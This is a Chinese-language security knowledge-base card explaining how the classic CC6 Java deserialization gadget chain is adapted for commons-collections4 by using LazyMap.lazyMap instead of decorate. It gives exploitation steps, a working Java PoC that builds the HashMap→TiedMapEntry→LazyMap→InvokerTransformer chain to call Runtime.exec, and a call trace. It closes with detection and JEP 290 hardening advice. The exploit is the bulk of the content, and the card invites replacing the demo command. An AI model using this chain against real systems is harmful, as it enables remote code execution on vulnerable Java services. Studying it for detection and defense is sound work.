---
id: web-java-deser-commonscollections4-cc6-lazymap-static-factory-runtime-exec
title: commons-collections4 复用 CC6 链：LazyMap.lazyMap 静态工厂替代 decorate，HashMap→TiedMapEntry.hashCode→LazyMap.get→InvokerTransformer 执行 Runtime.exec
type: scenario
domain: web
path: web/java/deserialization
technique: cc6-collections4-lazymap-lazymap-tiedmapentry-runtime-exec
aliases:
- CC6 collections4 版
- commons-collections4 CC6
- LazyMap.lazyMap 替代 decorate
- collections4 TiedMapEntry 链
- commons-collections4 InvokerTransformer RCE
tags:
- java
- deserialization
- gadget
- commons-collections4
- cc6
- lazymap
- tiedmapentry
- chainedtransformer
- invokertransformer
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V774
  verified_at: '2026-11-14T17:35:37+08:00'
  notes: 已对照原文及截图核对：LazyMap 仅剩 lazyMap(Map,Transformer) 静态工厂（图01 源码）与原文一致；HashMap→TiedMapEntry.hashCode→LazyMap.get→ChainedTransformer→InvokerTransformer→Runtime.exec 链路、假链+反射改 iTransformers+remove 缓存键的构造时序与原文 POC 一致；链尾 ConstantTransformer(1) 吞 Process 与原文一致。未实机复现。
---

## 一句话结论

当目标 classpath 只有 commons-collections4 而不是老版 commons-collections 3.x 时，经典 CC6 链依然可用：唯一的 API 差异是 `LazyMap` 的静态工厂从 3.x 的 `LazyMap.decorate(map, factory)` 变成了 4.x 的 `LazyMap.lazyMap(map, factory)`（`decorate` 已被移除），其余 `HashMap.readObject → TiedMapEntry.hashCode → LazyMap.get → ChainedTransformer → InvokerTransformer → Runtime.exec` 链路完全一致，且不依赖 `AnnotationInvocationHandler`，对 JDK 版本不敏感。

## 原理

- **入口**：`HashMap.readObject()` 逐个恢复键值并计算 `hash(key)`，内部调用 `key.hashCode()`。当 key 是 `org.apache.commons.collections4.keyvalue.TiedMapEntry` 时，其 `hashCode()` 实现为 `getValue().hashCode() ^ getKey().hashCode()`，而 `getValue()` 实际执行 `map.get(key)`，`map` 与 `key` 均由构造器注入、攻击者可控。
- **触发段**：把 `map` 设为 commons-collections4 的 `LazyMap`，`LazyMap.get(key)` 在内部 map 不包含该 key 时调用 `factory.transform(key)` 并把结果缓存进 map。`factory` 为 `ChainedTransformer`。
- **攻击段**：`ChainedTransformer` 依次执行 `ConstantTransformer(Runtime.class)` → `InvokerTransformer("getMethod", {String.class, Class[].class}, {"getRuntime", new Class[0]})` → `InvokerTransformer("invoke", {Object.class, Object[].class}, {null, new Class[0]})` → `InvokerTransformer("exec", {String.class}, {"calc"})`，最终调用 `Runtime.getRuntime().exec()`。链尾放一个 `ConstantTransformer(1)` 吞掉 `Process` 对象，避免不可序列化的 `ProcessImpl` 被写入缓存 map。
- **为什么 collections4 仍可用**：commons-collections4 4.0 的 `LazyMap` 只提供 `lazyMap(Map, Transformer)` 静态工厂（源码即 `return new LazyMap<>(map, factory)`），`InvokerTransformer` 仍实现 `Serializable`，且不像老版 3.2.2 那样有 `FunctorUtils.checkUnsafeSerialization()` 的开关限制；因此整条 CC6 链只需替换这一处 API 即可在新包上落地。
- **构造时序（与 3.x CC6 相同）**：直接装真实 transformer 时，`expMap.put(tme, "value")` 会提前触发整条链（`exec` 返回 `ProcessImpl` 不可序列化，payload 写不出来），所以先用 `new ChainedTransformer(new ConstantTransformer(1))` 假链构造，put 完成后再反射替换 `ChainedTransformer.iTransformers`；`LazyMap.get` 只在 key 不存在时触发 transform，构造过程已把 `"key"` 写入内部 map 缓存，必须 `outMap.remove("key")` 删除缓存键。

## 触发条件

- 目标 classpath 使用 `org.apache.commons.collections4`（4.0 等可序列化 Transformer 的版本），存在 Java 原生反序列化入口，且未过滤 `TiedMapEntry`、`LazyMap`、`InvokerTransformer`。
- JDK 版本不限：链不经过 `AnnotationInvocationHandler`，原文注释明确高版本 JDK 也可成功。
- 攻击者能控制反序列化对象图，且 `Runtime.exec` 命令可落地。

## 利用步骤

1. 构造真实 transformer 数组：`ConstantTransformer(Runtime.class)` + 三个 `InvokerTransformer`（getMethod/invoke/exec）+ 末尾 `ConstantTransformer(1)`。
2. 用假链 `new ChainedTransformer(new Transformer[]{new ConstantTransformer(1)})` 调 `LazyMap.lazyMap(innerMap, chain)` 得到 LazyMap；`new TiedMapEntry(lazyMap, "key")`。
3. 另建独立 `HashMap expMap`，`expMap.put(tiedMapEntry, "value")` 只触发假链。
4. `outMap.remove("key")` 删除构造期写入的缓存键，保证反序列化时 `LazyMap.get` 走 `transform`。
5. 反射取 `ChainedTransformer.iTransformers`，替换为真实 transformer 数组。
6. 序列化 `expMap` 发送到目标；`HashMap.readObject → hash(key) → TiedMapEntry.hashCode → LazyMap.get → ChainedTransformer → Runtime.exec` 触发命令执行。
7. 验证可用后按授权范围替换命令。

## PoC

```java
Transformer[] fake = { new ConstantTransformer(1) };
Transformer[] real = {
    new ConstantTransformer(Runtime.class),
    new InvokerTransformer("getMethod", new Class[]{String.class, Class[].class},
        new Object[]{"getRuntime", new Class[0]}),
    new InvokerTransformer("invoke", new Class[]{Object.class, Object[].class},
        new Object[]{null, new Class[0]}),
    new InvokerTransformer("exec", new Class[]{String.class}, new String[]{"calc"}),
    new ConstantTransformer(1)
};
ChainedTransformer chain = new ChainedTransformer(fake);

Map innerMap = new HashMap();
Map outMap = LazyMap.lazyMap(innerMap, chain);      // collections4：decorate 已移除
TiedMapEntry tme = new TiedMapEntry(outMap, "key");

Map expMap = new HashMap();
expMap.put(tme, "value");                            // 假链，仅构造对象图
outMap.remove("key");                                // 删除缓存键，保证 get 触发 transform

Field f = ChainedTransformer.class.getDeclaredField("iTransformers");
f.setAccessible(true);
f.set(chain, real);                                  // 切换为真实链后序列化 expMap
```

```text
HashMap.readObject()
  HashMap.hash(key)
    TiedMapEntry.hashCode()
      TiedMapEntry.getValue()
        LazyMap.get("key")            // key 不在内部 map 中
          ChainedTransformer.transform("key")
            ConstantTransformer        -> Runtime.class
            InvokerTransformer         -> getMethod("getRuntime")
            InvokerTransformer         -> invoke
            InvokerTransformer         -> exec("calc")
```

## 变体与关联

- 3.x 对照：[[web-java-deser-commonscollections-cc6-hashmap-hashset-invokertransformer]] 描述 `LazyMap.decorate` 的经典 CC6；本条为 commons-collections4 环境的同链适配，API 由 `decorate` 变为 `lazyMap`，且不受 3.2.2 `checkUnsafeSerialization` 开关约束。
- 入口变体：外层容器可换 `HashSet`（`readObject → map.put(e, PRESENT)`）或其它调用 `hashCode` 的容器；harness 也可用 `TiedMapEntry` 放进被装饰 map 之外的其他 map。
- 攻击段变体：`InvokerTransformer` 链可换成 `InvokerTransformer("newTransformer")` + `TemplatesImpl` 字节码加载（参考 CC2/CC4 卡），隐蔽性更高。
- 关联：[[web-java-deser-commonscollections-cc1-lazymap-proxy]]（CC1 的 LazyMap 路径依赖 `AnnotationInvocationHandler`，8u71+ 失效）、[[web-java-deser-commonscollections-cc2-chained-invoker-priorityqueue]]、[[web-java-deser-commonscollections-cc4-priorityqueue-templatesimpl]]。
- 边界：JEP 290 白名单/RASP 拦截 `InvokerTransformer`、`LazyMap` 时失效；`exec` 在构造期误触发会污染缓存（必须假链 + remove 键）。

## 检测与防御

- 检测：序列化流中出现 `org.apache.commons.collections4.keyvalue.TiedMapEntry`、`org.apache.commons.collections4.map.LazyMap`、`ChainedTransformer`、`InvokerTransformer` 组合；反序列化后加载新类、反射 `getMethod/invoke`、`Runtime.exec`。
- 修复：消除不可信 Java 原生反序列化；避免暴露接受原生序列化数据的接口。
- 加固：JEP 290 `ObjectInputFilter` 白名单拒绝 `org.apache.commons.collections4.functors.*`、`TiedMapEntry`、`LazyMap` 等非业务类；对反序列化入口做签名与来源校验。
